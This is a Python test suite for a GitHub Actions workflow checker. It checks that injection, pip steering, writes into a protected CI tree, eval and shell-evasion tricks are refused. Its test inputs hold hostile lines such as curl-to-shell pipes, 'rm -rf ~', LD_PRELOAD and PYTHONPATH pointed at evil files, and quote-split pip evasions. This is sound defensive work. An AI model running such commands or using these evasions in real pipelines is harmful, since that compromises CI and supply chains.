    def test_pip_install_outside_the_one_requirements_file_is_refused(self) -> None:
        base = "pip install --require-hashes --only-binary :all:"
        for name, (run, needle) in {
            "same file twice": (f"{base} -r {_REQS} -r {_REQS}", "2 times, not exactly once"),
            "second file": (f"{base} -r {_REQS} -r other.txt", "'other.txt' is not"),
            "other file": (f"{base} -r r.txt", "'r.txt' is not"),
            "relative canonical file": (f"{base} -r .github/ci/requirements.txt", "is not"),
            "bare package": (f"{base} -r {_REQS} pyyaml", "'pyyaml' is outside"),
            "editable": (f"{base} -r {_REQS} -e .", "'-e' is outside"),
            "url": (f"{base} -r {_REQS} https://x/p.whl", "'https://x/p.whl' is outside"),
            "url requirements": (f"{base} -r https://x/r.txt", "'https://x/r.txt' is not"),
            "no requirements": (base, "lacks"),
        }.items():
            with self.subTest(name):
                self.ci(f"steps:\n  - name: P\n    run: {run!r}\n")
                self.assertRefused("step 'P' run:", needle)

    def test_every_pip_spelling_is_seen(self) -> None:
        for run in (
            "python3 -m pip install pyyaml",
            "python3 -mpip install pyyaml",
            f"python3 -mpip install --require-hashes --only-binary :all: -r {_REQS}",
            "python3 -m  pip install pyyaml",
            "pip3.12 install pyyaml",
            "pipx run pyyaml",
            "easy_install pyyaml",
            "EASY_INSTALL pyyaml",
        ):
            with self.subTest(run=run):
                self.ci(f"steps:\n  - name: P\n    run: {run!r}\n")
                self.assertRefused("step 'P' run:")

    def test_canonical_hashed_pip_install_passes(self) -> None:
        for run in (
            f"PIP_CONFIG_FILE=/dev/null python3 -m pip install --isolated --require-hashes --only-binary :all: -r {_REQS}",
            "pip --version",
        ):
            with self.subTest(run=run):
                self.ci(f"steps:\n  - name: P\n    run: {run!r}\n")
                self.assertEqual(self.fx.errors(), [])

    def test_hash_checked_install_outside_the_canonical_form_is_refused(self) -> None:
        for run, needle in (
            (f"python3 -m pip install --quiet --require-hashes --only-binary :all: -r {_REQS}", "'--quiet'"),
            (f"pip install --only-binary=:all: --require-hashes --requirement {_REQS}", "pip runs as"),
            (f"python3 -m pip install --isolated --require-hashes --only-binary :all: -r {_REQS}", "environment prefix"),
            (f"PIP_CONFIG_FILE=/dev/null python -m pip install --isolated --require-hashes --only-binary :all: -r {_REQS}", "pip runs as"),
            (f"PIP_CONFIG_FILE=/dev/null python3 -m pip install --require-hashes --only-binary :all: -r {_REQS}", "not exactly"),
            (f"PIP_CONFIG_FILE=/dev/null python3 -m pip install --isolated --only-binary :all: --require-hashes -r {_REQS}", "not exactly"),
        ):
            with self.subTest(run=run):
                self.ci(f"steps:\n  - name: P\n    run: {run!r}\n")
                self.assertRefused("step 'P' run:", needle)


class TestTypedExpressionAndShellReads(unittest.TestCase):
    """Expression bodies are parsed, never regex-scanned; pip is one canonical
    command; shell words are judged after quote removal."""

    def setUp(self) -> None:
        self._tmpdir = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmpdir.cleanup)
        self.fx = WorkflowFixture(self._tmpdir.name)

    def assertRefused(self, *needles: str) -> list[str]:
        errors = self.fx.errors()
        self.assertTrue(any(all(n in e for n in needles) for e in errors), errors)
        return errors

    def run_refused(self, run: str, *needles: str) -> None:
        with self.subTest(run=run):
            self.fx.workflow("ci.yml", _ci(_block(run)))
            self.assertRefused("step 'P' run:", *needles)

    def run_accepted(self, run: str) -> None:
        with self.subTest(run=run):
            self.fx.workflow("ci.yml", _ci(_block(run)))
            self.assertEqual(self.fx.errors(), [])

    # ---- expression bodies end at the first `}}` outside a literal ------

    def test_close_braces_inside_a_literal_do_not_end_the_expression(self) -> None:
        for run in (
            "echo X=1 >> ${{ '}}' != '' && github.env }}",
            "echo ${{ ('}}' == 'x') || github.path }}",
            "echo ${{ '}}' != '' && env }}",
        ):
            self.run_refused(run, "written only through")

    def test_close_braces_inside_a_literal_outside_run_are_refused(self) -> None:
        self.fx.workflow(
            "ci.yml",
            _ci(f"steps:\n  - uses: some/action@{_PINNED_SHA}\n    with:\n      t: \"${{{{ '}}}}' && github.env }}}}\"\n"),
        )
        self.assertRefused("with.t", "written only through")

    def test_unterminated_expression_is_refused(self) -> None:
        self.run_refused("echo ${{ github.ref", "outside the expression grammar")
        self.run_refused("echo ${{ 'x }}", "outside the expression grammar")

    # ---- pip: one canonical env-isolated invocation ---------------------

    def test_pip_steered_through_env_or_config_is_refused(self) -> None:
        self.run_refused(
            "PIP_REQUIREMENT=/tmp/evil.txt python -m pip install --isolated --require-hashes "
            f"--only-binary :all: -r {_REQS}",
            "pip environment variable",
        )
        self.run_refused(f"PIP_REQUIREMENT=/tmp/evil.txt {_CANONICAL_PIP}", "pip environment variable")
        self.run_refused(
            "PIP_CONFIG_FILE=/tmp/p.conf python3 -m pip install --isolated --require-hashes "
            f"--only-binary :all: -r {_REQS}",
            "pip environment variable",
        )
        self.run_refused(
            "mkdir -p ~/.config/pip && printf '[global]\\nno-binary = :all:\\n' > ~/.config/pip/pip.conf",
            "pip config file",
        )

    def test_pip_env_key_at_every_scope_is_refused(self) -> None:
        step = f"steps:\n  - name: P\n    run: '{_CANONICAL_PIP}'\n"
        for name, doc in {
            "workflow": _ci(step, top="env:\n  PIP_REQUIREMENT: /tmp/evil.txt\n"),
            "job": _ci("env:\n  PIP_REQUIREMENT: /tmp/evil.txt\n" + step),
            "step": _ci(f"steps:\n  - name: P\n    env:\n      PIP_REQUIREMENT: /tmp/evil.txt\n    run: '{_CANONICAL_PIP}'\n"),
        }.items():
            with self.subTest(name):
                self.fx.workflow("ci.yml", doc)
                self.assertRefused("PIP_REQUIREMENT", "pip environment variable")

    def test_canonical_pip_install_passes(self) -> None:
        self.run_accepted(_CANONICAL_PIP)

    # ---- no runner-file name assembled across a splice ------------------

    def test_runner_file_name_assembled_across_an_expression_is_refused(self) -> None:
        for run in (
            "echo A=b >> \"$GITHUB_${{ 'ENV' }}\"",
            "echo A=b >> $GITHUB_${{ matrix.f }}",
            "echo A=b >> $GITHUB_${{ inputs.f }}",
            "echo A=b >> $GITHUB_${{ env.F }}",
            "echo A=b >> $${{ 'GITHUB_' }}ENV",
        ):
            self.run_refused(run, "splices")

    def test_expression_after_a_plain_word_is_refused(self) -> None:
        self.run_refused("cp target/release/ipe${{ matrix.ext }} dist/", "splices", "env:")
        self.run_refused("cargo nextest run --partition count:${{ matrix.shard }}/4", "splices", "env:")

    # ---- no `${{ }}` in any shell-text position ---------------------------

    _CONTEXTS = (
        "github.event.issue.title",
        "github.event.pull_request.head.ref",
        "github.head_ref",
        "github.event.comment.body",
        "inputs.tag",
        "needs.a.outputs.b",
        "steps.s.outputs.o",
        "matrix.x",
        "github.repository",
        "runner.temp",
    )

    def test_every_context_in_a_workflow_run_is_refused(self) -> None:
        for ctx in self._CONTEXTS:
            self.run_refused(f'echo "${{{{ {ctx} }}}}"', "splices", "shell text")

    def test_every_context_in_a_composite_run_is_refused(self) -> None:
        for ctx in self._CONTEXTS:
            with self.subTest(ctx=ctx):
                self.fx.composite(
                    "spl",
                    "name: spl\ndescription: d\nruns:\n  using: composite\n  steps:\n"
                    f"    - name: S\n      shell: bash\n      run: echo \"${{{{ {ctx} }}}}\"\n",
                )
                self.assertRefused("run:", "splices", "shell text")

    def test_expression_in_a_github_script_is_refused(self) -> None:
        for uses in ("actions/github-script", "Actions/GitHub-Script"):
            with self.subTest(uses=uses):
                self.fx.workflow(
                    "ci.yml",
                    _ci(
                        f"steps:\n  - name: P\n    uses: {uses}@{_PINNED_SHA}\n    with:\n"
                        "      script: |\n        core.info(`${{ github.event.issue.title }}`)\n"
                    ),
                )
                self.assertRefused("with.script", "splices", "shell text")

    def test_eval_in_run_is_refused(self) -> None:
        for run in ('eval "$X"', 'e""val "$X"', 'true && eval "$X"'):
            self.run_refused(run, "`eval`")

    def test_invoke_expression_in_run_is_refused(self) -> None:
        for run in ('Invoke-Expression $env:X', 'iex $env:X', 'IEX $env:X'):
            self.run_refused(run, "`eval`", "Invoke-Expression")

    def _vm_step(self, with_: str) -> None:
        self.fx.workflow(
            "ci.yml",
            _ci(
                f"steps:\n  - name: V\n    uses: vmactions/freebsd-vm@{_PINNED_SHA}\n"
                "    env:\n      TAG: ${{ github.head_ref }}\n"
                f"    with:\n      envs: 'TAG'\n      disable-cache: \"true\"\n{with_}"
            ),
        )

    def test_expression_in_an_action_shell_input_is_refused(self) -> None:
        for key in ("run", "prepare", "Run", "command"):
            for ctx in ("github.event.issue.title", "matrix.x"):
                with self.subTest(key=key, ctx=ctx):
                    self._vm_step(f"      {key}: echo \"${{{{ {ctx} }}}}\"\n")
                    self.assertRefused(f"with.{key}", "splices", "shell text", "with.envs")

    def test_eval_in_an_action_shell_input_is_refused(self) -> None:
        self._vm_step('      run: eval "$TAG"\n')
        self.assertRefused("with.run", "`eval`")

    def test_non_string_action_shell_input_is_refused(self) -> None:
        self._vm_step("      run: [a, b]\n")
        self.assertRefused("with.run:", "a string")

    def test_action_shell_input_reading_a_forwarded_env_passes(self) -> None:
        self._vm_step('      prepare: pkg install -y curl\n      run: echo "$TAG"\n')
        self.assertEqual(self.fx.errors(), [])

    def test_value_through_env_passes(self) -> None:
        self.fx.workflow(
            "ci.yml",
            _ci(
                "steps:\n  - name: P\n    env:\n      TAG: \"${{ github.event.inputs.tag }}\"\n"
                "    run: gh release upload \"$TAG\"\n"
            ),
        )
        self.assertEqual(self.fx.errors(), [])
        self.fx.workflow(
            "ci.yml",
            _ci(
                "steps:\n  - name: P\n    shell: pwsh\n    env:\n      TAG: \"${{ inputs.tag }}\"\n"
                "    run: Write-Output $env:TAG\n"
            ),
        )
        self.assertEqual(self.fx.errors(), [])

    def test_expression_outside_shell_text_passes(self) -> None:
        self.fx.workflow(
            "ci.yml",
            _ci(
                "runs-on: ${{ matrix.os }}\nsteps:\n"
                "  - name: ${{ matrix.x }}\n    if: ${{ github.event_name == 'push' }}\n"
                "    env:\n      X: ${{ github.head_ref }}\n    run: echo \"$X\"\n"
                f"  - uses: some/action@{_PINNED_SHA}\n    with:\n      ref: ${{{{ github.head_ref }}}}\n"
                f"  - uses: actions/github-script@{_PINNED_SHA}\n    env:\n      T: ${{{{ github.event.issue.title }}}}\n"
                "    with:\n      script: core.info(process.env.T)\n"
            ).replace("    runs-on: ubuntu-latest\n", "", 1),
        )
        self.assertEqual(self.fx.errors(), [])

    # ---- defence in depth: shadowing, protected tree, installers --------

    def test_shell_function_or_alias_is_refused(self) -> None:
        for run in (
            "bash() { true; }",
            "sh () { true; }",
            "function bash { true; }",
            "alias bash=true",
            "shopt -s expand_aliases",
        ):
            self.run_refused(run, "shell function or alias")

    def test_write_into_the_protected_tree_is_refused(self) -> None:
        for run in (
            "echo x > .github/ci/requirements.txt",
            "echo x >> \"$GITHUB_WORKSPACE/.github/ci/requirements.txt\"",
            "echo x > \".github/\"ci/requirements.txt",
            "echo x > .GitHub/CI/requirements.txt",
            "cp /tmp/r .github/ci/requirements.txt",
            "cp /tmp/r .github/c*/requirements.txt",
            "sed -i s/a/b/ .github/ci/verify-manifest.py",
            "curl -o .github/ci/strict_yaml.py https://x",
            "tee .github/ci/x < /tmp/y",
            "rm -rf .github",
            "git checkout HEAD~1 -- .github/ci",
            "bash -c 'cp /tmp/r .github/ci/requirements.txt'",
            "bash <<'EOF'\ncp /tmp/r x\nEOF",
        ):
            self.run_refused(run, "writes into .github/ci/")

    def test_executing_or_reading_the_protected_tree_passes(self) -> None:
        self.run_accepted("python3 .github/ci/verify-manifest.py")
        self.run_accepted(".github/ci/artifact-guard.sh")

    def test_free_form_step_naming_the_tree_is_refused(self) -> None:
        for run in (
            "jq . .github/ci/deterministic-checks.json > /tmp/out.json",
            "python3 - <<'PY'\nimport sys\nsys.path.insert(0, \".github/ci\")\n"
            "def main():\n    open(\".github/ci/x\")\nmain()\nPY",
        ):
            with self.subTest(run=run):
                self.fx.workflow("ci.yml", _ci(_block(run)))
                self.assertRefused("step 'P' names", "but is not itself one of")

    def test_installers_outside_pip_hash_checking_are_refused(self) -> None:
        for run in (
            "uv pip install pyyaml",
            "uv tool install ruff",
            "pipx install pyyaml",
            "python3 setup.py install",
            "easy_install pyyaml",
        ):
            self.run_refused(run)

    def test_quote_split_legacy_command_is_refused(self) -> None:
        self.run_refused('echo "::set-""env name=A::b"', "written only through")


class TestToolOrderingAndClosedShells(unittest.TestCase):
    """The ordering rule: a step naming `.github/ci/**` runs only after
    closed pre-tool shapes, on a fresh GitHub-hosted runner; `shell:` is a
    closed set; pip is judged after quote removal; a shell runs only text
    the check reads."""

    def setUp(self) -> None:
        self._tmpdir = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmpdir.cleanup)
        self.fx = WorkflowFixture(self._tmpdir.name)

    def assertRefused(self, *needles: str) -> list[str]:
        errors = self.fx.errors()
        self.assertTrue(any(all(n in e for n in needles) for e in errors), errors)
        return errors

    def job_refused(self, steps: str, *needles: str, **kw: str) -> None:
        with self.subTest(steps=steps, **kw):
            self.fx.workflow("t.yml", _job(steps, **kw))
            self.assertRefused(*needles)

    def job_accepted(self, steps: str, **kw: str) -> None:
        with self.subTest(steps=steps, **kw):
            self.fx.workflow("t.yml", _job(steps, **kw))
            self.assertEqual(self.fx.errors(), [])

    def run_refused(self, run: str, *needles: str) -> None:
        with self.subTest(run=run):
            self.fx.workflow("ci.yml", _ci(_block(run)))
            self.assertRefused("step 'P' run:", *needles)

    def run_accepted(self, run: str) -> None:
        with self.subTest(run=run):
            self.fx.workflow("ci.yml", _ci(_block(run)))
            self.assertEqual(self.fx.errors(), [])

    # ---- ordering: closed pre-tool shapes, then the tool ----------------

    def test_closed_pre_tool_shapes_then_the_tool_pass(self) -> None:
        self.job_accepted(
            f"- uses: {_CHECKOUT}\n  with:\n    persist-credentials: false\n"
            f"- uses: {_SETUP_PY}\n  with:\n    python-version: '3.12'\n"
            + _run("Pip", _LIVE_PIP)
            + _run("Verify", _TOOL)
            + _run("Guard", ".github/ci/artifact-guard.sh")
        )

    def test_helper_call_after_a_build_step_passes(self) -> None:
        self.job_accepted(
            f"- uses: {_CHECKOUT}\n"
            + _run("Build", "cargo build")
            + _run("Env", 'bash "$GITHUB_WORKSPACE/.github/ci/github-env.sh" CI_JOB_BIN_NAME ipe')
        )

    def test_tool_after_a_free_form_step_is_refused(self) -> None:
        for pre in (
            "echo hi",
            "cargo build",
            "d=.git; cp /tmp/e ${d}hub/ci/verify-manifest.py",
            "cd .github; cp /tmp/e ci/verify-manifest.py",
            "python3 -c 'open(\".github/ci/x\",\"w\")'",
            "tar xf /tmp/evil.tar",
            "git checkout HEAD~1 -- .",
            "find . -name x -exec cp /tmp/e {} ';'",
        ):
            self.job_refused(
                f"- uses: {_CHECKOUT}\n" + _run("Pre", pre) + _run("Verify", _TOOL),
                "step 'Verify'", "after step 'Pre'", "outside the closed pre-tool shapes",
            )

    def test_tool_after_an_action_outside_the_closed_shapes_is_refused(self) -> None:
        for pre in (
            "- name: Pre\n  uses: actions/checkout@v4\n",
            f"- name: Pre\n  uses: actions/checkout@{_PINNED_SHA}\n",
            f"- name: Pre\n  uses: {_CHECKOUT}\n  with:\n    ref: evil\n",
            f"- name: Pre\n  uses: {_SETUP_PY}\n  with:\n    python-version: '3.12'\n    cache: pip\n",
            f"- name: Pre\n  uses: {_SETUP_PY}\n  with:\n    python-version: '3.12'\n    mirror: https://evil.example\n",
            f"- name: Pre\n  uses: actions/setup-python@{_PINNED_SHA}\n  with:\n    python-version: '3.12'\n",
            f"- name: Pre\n  uses: some/action@{_PINNED_SHA}\n",
            f"- name: Pre\n  uses: {_CHECKOUT}\n  env:\n    PYTHONPATH: /tmp\n",
        ):
            self.job_refused(pre + _run("Verify", _TOOL), "step 'Verify'", "after step 'Pre'")

    def test_tool_runner_outside_fresh_hosted_labels_is_refused(self) -> None:
        for runs_on in (
            "self-hosted", "'${{ matrix.os }}'", "[self-hosted, linux]", "my-ubuntu-latest",
            "windows-latest", "macos-latest", "ubuntu-latest-evil",
        ):
            self.job_refused(
                f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL),
                "not one literal GitHub-hosted Ubuntu label", runs_on=runs_on,
            )

    def test_tool_job_with_a_container_or_services_is_refused(self) -> None:
        for key in ("container", "services"):
            body = "container: node@sha256:" + "0" * 64 + "\n" if key == "container" else (
                "services:\n  db:\n    image: postgres@sha256:" + "0" * 64 + "\n"
            )
            self.job_refused(
                f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL), f"with a job {key}:", job=body,
            )

    def test_tool_under_a_working_directory_is_refused(self) -> None:
        self.job_refused(
            f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL, "working-directory: sub\n"),
            "under a working-directory:",
        )
        self.job_refused(
            f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL),
            "job defaults.run.working-directory", job="defaults:\n  run:\n    working-directory: sub\n",
        )
        self.job_refused(
            f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL),
            "workflow defaults.run.working-directory", top="defaults:\n  run:\n    working-directory: sub\n",
        )

    def test_tool_under_an_interpreter_steering_env_is_refused(self) -> None:
        self.job_refused(
            f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL, "env:\n  PYTHONPATH: /tmp/evil\n"),
            "step 'Verify'", "PYTHONPATH",
        )
        self.job_refused(
            f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL), "job env", "PYTHONPATH",
            job="env:\n  PYTHONPATH: /tmp/evil\n",
        )
        self.job_refused(
            f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL), "workflow env", "LD_PRELOAD",
            top="env:\n  LD_PRELOAD: /tmp/evil.so\n",
        )

    def test_tool_job_rust_env_passes(self) -> None:
        self.job_accepted(
            f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL, "env:\n  GH_TOKEN: x\n"),
            job="env:\n  REPO: x\n",
            top="env:\n  CARGO_TERM_COLOR: always\n  CARGO_INCREMENTAL: '0'\n",
        )

    # ---- a step naming the tree is itself a closed shape ----------------

    def test_tool_step_that_is_not_a_pure_tool_run_is_refused(self) -> None:
        for run in (
            "./tools/x.sh; python3 .github/ci/verify-manifest.py",
            "make\npython3 .github/ci/verify-manifest.py",
            "curl -s https://e.x/p | python3 -\npython3 .github/ci/verify-manifest.py",
            "python3 -c \"open('.git'+'hub/ci/verify-manifest.py','w').write('')\"\n"
            "python3 .github/ci/verify-manifest.py",
            "python3 .github/ci/verify-manifest.py ${{ needs.a.outputs.b }}",
            "python3 .github/ci/verify-manifest.py\n-rf",
            "python3 .github/ci/verify-manifest.py\nrm -rf ~",
            "python3 .github/ci/nope.py",
            "python3 .github/ci/artifact-guard.sh",
            "bash .github/ci/verify-manifest.py",
            "python3 .github/ci/../ci/verify-manifest.py",
            "python3 .github/ci/verify-manifest.py > /tmp/o",
            "python3 .github/ci/verify-manifest.py --x=$(id)",
        ):
            with self.subTest(run=run):
                self.fx.workflow("t.yml", _job(f"- uses: {_CHECKOUT}\n" + _block_step("Verify", run)))
                self.assertRefused("step 'Verify' names", "but is not itself one of")

    def test_free_form_step_before_the_tool_is_refused(self) -> None:
        for pre in (
            "curl -s https://e.x/p | python3 -",
            "python3 -c \"open('.git'+'hub/ci/verify-manifest.py','w').write('')\"",
            "make",
        ):
            self.job_refused(
                f"- uses: {_CHECKOUT}\n" + _block_step("Pre", pre) + _run("Verify", _TOOL),
                "step 'Verify'", "after step 'Pre'",
            )

    def test_pure_tool_runs_pass(self) -> None:
        for run in (
            "python3 .github/ci/verify-manifest.py",
            "bash .github/ci/artifact-guard.sh",
            ".github/ci/artifact-guard.sh",
        ):
            self.job_accepted(f"- uses: {_CHECKOUT}\n" + _run("Verify", run))

    def test_unlisted_tool_argv_is_no_tool_run(self) -> None:
        for run in ("python3 .github/ci/verify-manifest.py -v --strict", "python3 .github/ci/rerun_policy.py --x"):
            self.job_refused(f"- uses: {_CHECKOUT}\n" + _run("Verify", run), "step 'Verify'", "closed pre-tool shapes")

    # ---- env is one allowlist ------------------------------------------

    def test_env_outside_the_tool_allowlist_is_refused(self) -> None:
        for steps, kw, needles in (
            (
                f"- uses: {_SETUP_PY}\n  with:\n    python-version: '3.12'\n  env:\n    TAR_OPTIONS: --to-command=sh\n"
                + _run("Verify", _TOOL),
                {}, ("step 'Verify'", "after step"),
            ),
            (
                f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL),
                {"job": "env:\n  TAR_OPTIONS: --to-command=sh\n"}, ("job env", "TAR_OPTIONS"),
            ),
            (
                f"- uses: {_CHECKOUT}\n- uses: {_CHECKOUT}\n  env:\n    XDG_CONFIG_HOME: /tmp/x\n"
                + _run("Verify", _TOOL),
                {}, ("step 'Verify'", "after step"),
            ),
            (
                f"- uses: {_CHECKOUT}\n" + _run("Pip", _LIVE_PIP, "env:\n  OPENSSL_CONF: /tmp/o\n")
                + _run("Verify", _TOOL),
                {}, ("step 'Pip'", "not itself one of"),
            ),
            (
                f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL, "env:\n  OPENSSL_CONF: /tmp/o\n"),
                {}, ("step 'Verify'", "OPENSSL_CONF"),
            ),
            (
                f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL, "env:\n  GCONV_PATH: /tmp/g\n"),
                {}, ("step 'Verify'", "GCONV_PATH"),
            ),
            (
                f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL),
                {"job": "env:\n  CARGO_TERM_COLOR: always\n"}, ("job env", "CARGO_TERM_COLOR"),
            ),
            (
                f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL, "env:\n  gh_token: x\n"),
                {}, ("step 'Verify'", "gh_token"),
            ),
        ):
            self.job_refused(steps, *needles, **kw)

    # ---- no path spelling or working directory reaches the tree unnamed --

    def test_backslash_tree_path_on_windows_is_refused(self) -> None:
        steps = f"- uses: {_CHECKOUT}\n" + _run("Verify", "python3 .github\\ci\\verify-manifest.py", "shell: pwsh\n")
        self.job_refused(steps, "step 'Verify' names", "but is not itself one of", runs_on="windows-latest")
        self.job_refused(steps, "not one literal GitHub-hosted Ubuntu label", runs_on="windows-latest")

    def test_working_directory_with_a_github_component_is_refused(self) -> None:
        for wd in (".github", "./.GitHub/", "sub/../.github", ".github\\ci", "${{ env.D }}", "$HOME"):
            self.job_refused(
                f"- uses: {_CHECKOUT}\n" + _run("Verify", "python3 ci/verify-manifest.py", f"working-directory: {json.dumps(wd)}\n"),
                "step 'Verify' working-directory:", "refused",
            )
        self.job_refused(
            f"- uses: {_CHECKOUT}\n" + _run("Verify", "python3 ci/verify-manifest.py"),
            "job 't' defaults.run.working-directory '.github'", job="defaults:\n  run:\n    working-directory: .github\n",
        )
        self.job_refused(
            f"- uses: {_CHECKOUT}\n" + _run("Verify", "python3 ci/verify-manifest.py"),
            "t.yml defaults.run.working-directory '.github'", top="defaults:\n  run:\n    working-directory: .github\n",
        )

    def test_working_directory_symlinked_to_the_tree_is_refused(self) -> None:
        os.symlink(".github", os.path.join(self.fx.repo, "gh"))
        self.job_refused(
            f"- uses: {_CHECKOUT}\n" + _run("Verify", "python3 ci/verify-manifest.py", "working-directory: gh\n"),
            "resolves on disk to a .github component",
        )

    def test_plain_working_directory_outside_a_tool_job_passes(self) -> None:
        self.job_accepted(_run("Build", "cargo build", "working-directory: src\n"))

    def test_composite_step_naming_the_tree_is_refused(self) -> None:
        self.fx.composite(
            "w", "runs:\n  using: composite\n  steps:\n    - shell: bash\n      run: python3 .github/ci/verify-manifest.py\n",
        )
        self.job_refused(f"- uses: {_CHECKOUT}\n- uses: ./.github/actions/w\n", "a composite step runs wherever")

    def test_regex_dot_star_is_not_a_tree_reference(self) -> None:
        self.job_accepted(_run("Build", "cargo build") + _run("Grep", "grep -E '.*/ci' x.txt"))

    # ---- shell: is a closed set ----------------------------------------

    def test_step_shell_outside_the_closed_set_is_refused(self) -> None:
        for shell in ("bash -c 'cp /tmp/e .github/ci/x; bash {0}'", "python {0}", "sh", "bash {0}", "cmd"):
            with self.subTest(shell=shell):
                self.fx.workflow("ci.yml", _ci(f"steps:\n  - name: P\n    shell: {shell!r}\n    run: echo hi\n"))
                self.assertRefused("shell:", "is one of")

    def test_defaults_shell_outside_the_closed_set_is_refused(self) -> None:
        step = "steps:\n  - name: P\n    run: echo hi\n"
        self.fx.workflow("ci.yml", _ci("defaults:\n  run:\n    shell: sh\n" + step))
        self.assertRefused("defaults.run.shell", "is one of")
        self.fx.workflow("ci.yml", _ci(step, top="defaults:\n  run:\n    shell: python {0}\n"))
        self.assertRefused("defaults.run.shell", "is one of")

    def test_closed_step_shells_pass(self) -> None:
        for shell in ("bash", "pwsh", "powershell"):
            with self.subTest(shell=shell):
                self.fx.workflow("ci.yml", _ci(f"steps:\n  - name: P\n    shell: {shell}\n    run: echo hi\n"))
                self.assertEqual(self.fx.errors(), [])

    # ---- pip is matched after quote removal -----------------------------

    def test_quote_split_pip_is_refused(self) -> None:
        for run in (
            'python3 -m p""ip install evil',
            'python3 -m "p"ip install evil',
            "python3 -m p''ip install evil",
            "python3 -m pi\\p install evil",
        ):
            self.run_refused(run, "pip")

    # ---- a shell runs only text the check reads -------------------------

    def test_shell_program_the_check_cannot_read_is_refused(self) -> None:
        for run in (
            "bash -xc 'cp /tmp/e .github/ci/x'",
            "bash -o pipefail -c 'cp /tmp/e .github/ci/x'",
            "bash -e -o errexit -c 'cp /tmp/e .github/ci/x'",
            "bash <<< 'cp /tmp/e .github/ci/x'",
            "echo x | bash",
            "curl https://x | sh",
            "cat .github/ci/x | sh",
            "cat -n f | sh",
            "bash +c 'x'",
            "bash -o",
            "bash -c",
            "bash --rcfile /tmp/r -c 'echo'",
        ):
            self.run_refused(run, "writes into .github/ci/")

    def test_wrapper_with_flags_or_xargs_is_refused(self) -> None:
        for run in (
            "env -u python3 cp /tmp/e .github/ci/x",
            "exec -a python3 cp /tmp/e .github/ci/x",
            "env -S 'cp /tmp/e .github/ci/x'",
            "ls | xargs cp -t .github/ci",
            "nice -n 5 cp /tmp/e .github/ci/x",
            "timeout 5 cp /tmp/e .github/ci/x",
        ):
            self.run_refused(run, "writes into .github/ci/")

    def test_brace_spelled_tree_write_is_refused(self) -> None:
        for run in (
            "cp /tmp/e {.github,x}/ci/y",
            "cp /tmp/e .{github,x}/ci/y",
            "cp /tmp/e .gi{t,x}hub/ci/y",
            "cp /tmp/e .github/{ci,x}/y",
        ):
            self.run_refused(run, "writes into .github/ci/")

    def test_shell_programs_the_check_reads_pass(self) -> None:
        for run in (
            "cat install.sh | sh",
            "a || bash -c 'echo ok'",
            "# see `curl https://x | sh` in the docs\necho ok",
            "bash -euxo pipefail -c 'echo ok'",
            "bash scripts/x.sh",
            "echo {a,b}/ci",
        ):
            self.run_accepted(run)

    # ---- a tool run's words are bash's words ------------------------------

    # Characters bash keeps inside a word that a looser splitter (`str.split`,
    # `\s`) would read as a blank.
    NON_BLANKS = ("\r", "\v", "\f", "\x85", " ", "\x1c", "\xa0")

    def test_tool_run_split_on_a_non_bash_blank_is_refused(self) -> None:
        for ch in self.NON_BLANKS:
            for run in (
                f"python3{ch}.github/ci/verify-manifest.py",
                f"python3 .github/ci/verify-manifest.py{ch}",
                f"{ch}python3 .github/ci/verify-manifest.py",
                f"python3 .github/ci/verify-manifest.py{ch}-v",
            ):
                with self.subTest(run=run):
                    self.assertIsNone(shared_mod.ToolRunText.parse(run))
                    self.assertIsNone(workflow_steps.ToolRun.parse(run, self.fx.root))
                    self.fx.workflow("t.yml", _job(f"- uses: {_CHECKOUT}\n" + _run("Verify", run)))
                    self.assertRefused("step 'Verify' names", "but is not itself one of")

    def test_tool_run_words_split_on_space_and_tab_only(self) -> None:
        text = shared_mod.ToolRunText.parse(" \tpython3 \t.github/ci/verify-manifest.py\t-v \n")
        self.assertIsNotNone(text)
        self.assertEqual(text.words if text else (), ("python3", ".github/ci/verify-manifest.py", "-v"))
        self.job_accepted(f"- uses: {_CHECKOUT}\n" + _run("Verify", "python3\t.github/ci/verify-manifest.py"))

    def test_shell_lex_blanks_are_bash_blanks(self) -> None:
        import shutil
        import subprocess

        bash = shutil.which("bash")
        if bash is None:
            self.skipTest("bash is not installed")
        # Every character bash could plausibly split on: ASCII controls,
        # every whitespace, and the non-ASCII spaces. Newline ends a command
        # instead, so it is not a word blank.
        candidates = {chr(i) for i in range(1, 0x80) if not chr(i).isprintable() or chr(i).isspace()}
        candidates |= {" ", "\x85", "\xa0", " ", " ", " ", " ", "　"}
        candidates.discard("\n")
        splits = set()
        for ch in sorted(candidates):
            out = subprocess.run(
                [bash, "--norc", "--noprofile", "-c", f"f() {{ echo $#; }}; f a{ch}b"],
                capture_output=True, text=True, check=False,
            ).stdout.strip()
            if out == "2":
                splits.add(ch)
        self.assertEqual(splits, set(shell_lex.BLANKS))

    def test_shell_lex_literal_words(self) -> None:
        import shutil
        import subprocess

        lex = shell_lex
        word = "".join(chr(i) for i in range(0x20, 0x7F) if lex.literal_words([chr(i)]) == (lex.LiteralWord(chr(i)),))
        self.assertEqual(lex.literal_words(["a", "--f=x,y"]), (lex.LiteralWord("a"), lex.LiteralWord("--f=x,y")))
        for bad in ("$X", "${X}", "a*", "a?", "[a]", "{a,b}", "~", "~/x", "a\\b", "'a'", '"a"', "`x`", "a b", "a\tb", "a\nb", "a!", "", "é"):
            with self.subTest(bad=bad):
                self.assertEqual(lex.literal_words(["ok", bad]), bad)
        bash = shutil.which("bash")
        if bash is None:
            self.skipTest("bash is not installed")
        # Every literal character, alone and in one word, reaches the argv
        # unchanged as one argument, even beside files a glob could match.
        with tempfile.TemporaryDirectory() as tmp:
            for name in ("a", "b", "ab"):
                open(os.path.join(tmp, name), "w").close()
            for w in [*word, word, "a" + word]:
                with self.subTest(word=w):
                    out = subprocess.run(
